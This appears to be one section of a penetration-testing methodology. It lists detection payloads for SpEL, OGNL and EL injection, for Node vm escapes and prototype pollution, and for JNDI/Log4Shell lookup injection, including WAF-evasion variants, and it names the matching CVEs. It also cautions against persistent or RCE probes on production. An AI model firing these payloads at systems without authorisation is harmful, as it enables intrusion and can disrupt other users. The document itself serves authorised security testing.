# 06 — Expression language, code eval, prototype pollution, lookups

## Expression languages (Java)
- **SpEL** (Spring): `${7*7}` / `#{7*7}`; proof `#{T(java.lang.Math).max(1847,593)}`; class access `T(java.lang.Runtime)` = exec reach.
  Hotspots: Spring Cloud Function `spring.cloud.function.routing-expression` header (CVE-2022-22963),
  Spring Cloud Gateway actuator routes (CVE-2022-22947), error-page/whitelabel echoes, `@Value` from user data.
- **OGNL** (Struts, Confluence): `%{1847*593}` in params/URL/`Content-Type`; Confluence `${@java.lang.Math@max(...)}` in URI (CVE-2022-26134 class).
- **JSF/EL**: `#{1847*593}`, `${facesContext}`. **MVEL/JEXL/Groovy**: rules engines, "custom formula", workflow builders.

## Eval-like sinks (any stack)
- "Formula", "custom field", "calculated column", "rules", "filter expression", "sandbox" features → test math first:
  `1847*593`, then language tells: `"a".repeat(3)` (JS), `"a"*3` (Python), `'a'.upcase` (Ruby), `strrev('ab')` (PHP).
- Node `vm` is NOT a sandbox: `this.constructor.constructor("return process")()` → reach = proof (no command needed).
- Python `eval` on input: `__import__('math').factorial(7)` → 5040 proof.

## Server-side prototype pollution (Node)
- JSON bodies merged into objects (`lodash.merge`, `Object.assign` deep variants). Detect safely, no exec:
  - `{"__proto__":{"json spaces":10}}` → Express JSON responses become indented (classic; it persists for every user until restart — prefer the status-code variant first).
  - `{"__proto__":{"status":510}}` / `{"constructor":{"prototype":{...}}}` → error status changes.
  - Prefer the non-persistent / self-limiting probes; pollution persists PER PROCESS for all users → affects others.
    CHECKPOINT before ANY prototype-pollution probe on production. Note it in the hand-off.
- Gadgets to RCE (child_process `shell`/`NODE_OPTIONS`/`execArgv`) → never fire on production; report reach + gadget evidence.

## JNDI / lookup injection (Log4Shell class)
- `${jndi:dns://<oob-token>.<oob>/a}` in headers (User-Agent, X-Forwarded-For, Referer, X-Api-Version), params,
  login usernames. DNS callback = vulnerable lookup. Use `dns://` (or `ldap://` only to YOUR oob, no payload class).
- Variants for WAFs: `${${lower:j}ndi:...}`, `${${::-j}${::-n}di:...}`.
- Also: Apache Commons Text `${script:...}`(Text4Shell) → only `${dns:...}`-style proof; Spring `${...}` placeholders.

## GraphQL / ORMs
Not RCE by themselves; look for custom scalars or resolvers that eval/convert — same math-first approach.
